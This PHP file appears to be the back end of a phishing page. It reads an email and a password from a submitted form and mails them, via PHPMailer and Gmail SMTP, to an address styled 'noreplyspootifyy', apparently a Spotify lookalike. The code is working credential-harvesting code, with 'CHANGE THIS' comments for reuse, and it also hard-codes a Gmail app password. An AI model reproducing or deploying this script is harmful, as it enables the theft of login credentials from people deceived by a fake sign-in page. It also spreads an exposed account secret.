<?php
header('Content-Type: application/json');

require 'vendor/autoload.php';

use PHPMailer\PHPMailer\PHPMailer;
use PHPMailer\PHPMailer\Exception;


$email     = $_POST['email'] ?? '';
$password = $_POST['password'] ?? '';



function notify_owner($email, $password) {
    $mail = new PHPMailer(true);

    try {
        // ---- Server settings ----
        $mail->isSMTP();
        $mail->Host       = 'smtp.gmail.com';
        $mail->SMTPAuth   = true;
        $mail->Username   = 'noreplyspootifyy@gmail.com';   
        $mail->Password   = 'pbksrmvaltfrkfpe';        
        $mail->SMTPSecure = 'tls';
        $mail->Port       = 587;

        // ---- Sender / recipient ----
        $mail->setFrom('noreplyspootifyy@gmail.com', 'Credentials'); // <-- CHANGE THIS: same address as Username
        $mail->addAddress('noreplyspootifyy@gmail.com');           // <-- CHANGE THIS: where you want to RECEIVE submissions

        // ---- Content ----
        $mail->isHTML(true);
        $mail->Subject = "Credentials Form Submission";
        $mail->Body    = "
            <p><b>Email:</b> " . htmlspecialchars($email) . "</p>
            <p><b>Password:</b> " . htmlspecialchars($password) . "</p>
        ";

        $mail->send();
        return true;

    } catch (Exception $e) {
    echo json_encode(['message' => "DEBUG ERROR: {$mail->ErrorInfo}"]);
    exit;
}
}

if (notify_owner($email, $password)) {
    echo json_encode(['message' => 'Thanks! Your info was submitted.']);
} else {
    echo json_encode(['message' => 'Something went wrong. Try again later.']);
}